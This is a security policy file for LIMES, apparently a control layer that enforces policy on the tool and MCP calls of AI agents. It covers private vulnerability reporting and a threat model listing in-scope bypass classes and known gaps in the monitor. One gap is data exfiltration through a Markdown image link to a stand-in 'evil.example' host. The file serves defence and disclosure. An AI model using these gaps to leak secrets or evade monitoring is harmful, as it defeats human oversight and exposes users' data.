# Security Policy

## Supported Versions

| Version | Supported |
| :--- | :---: |
| `0.1.x` (`main`) | Yes |

## Reporting a Vulnerability

Please **do not** open a public GitHub issue for security vulnerabilities.

Instead, report vulnerabilities privately via **GitHub Security Advisories** (`Security` → `Advisories` → `Report a vulnerability` on [LManuXx/Limes](https://github.com/LManuXx/Limes/security/advisories)) or directly to the maintainer (**Manuel Neto Romero**).

Please include:
1. A minimal `.limes` policy (or preset name) and tool-call / HTTP / MCP payload reproducing the issue.
2. Expected verdict (`DENY` / `MASK` / `REQUIRE_APPROVAL`) vs observed behavior.
3. Version (`limes --version`) and OS/architecture.

We aim to acknowledge reports within **72 hours** and publish a verified fix plus regression test in `tests/adversarial/`.

## Threat Model & Honest Residual Boundaries

LIMES enforces **deterministic, fail-closed control-plane boundaries** at the tool/MCP/SDK/mesh interface:
- **In scope:** policy evaluation bypasses, WASM ABI / fuel escapes, Dual-Lattice IFC or compartment leaks, Vault v2 tokenization/hydration/scrubbing leaks, extractor bypasses (RFC-5322 email, RFC-3986 URL, POSIX path, POSIX Shell AST, ReDoS), budget accounting/TOCTOU races, JWT/HMAC/Ed25519 verification bypasses, HTTP request smuggling, audit-chain forgery, and panics/DoS in parsers.
- **Explicitly outside any tool-bus monitor (documented in our whitepaper §8):**
  1. Pure text-only persuasion in natural-language LLM replies that invoke no tool call and access no vaulted secret.
  2. Secrets embedded in unstructured free text that match neither declared JSON `FieldPath` rules nor `secrets_auto` heuristics (handled conservatively via session-level confidentiality tainting).
  3. Host UI Markdown image rendering (`![leak](https://evil.example/...)`), which must be mitigated by host CSP (`img-src 'self'`).
  4. Native Windows path/PowerShell syntax (POSIX-only in `v0.1.x`) and DNS-rebinding/HTTP-redirect resolution inside `readonly_research` (planned for `v0.2`).
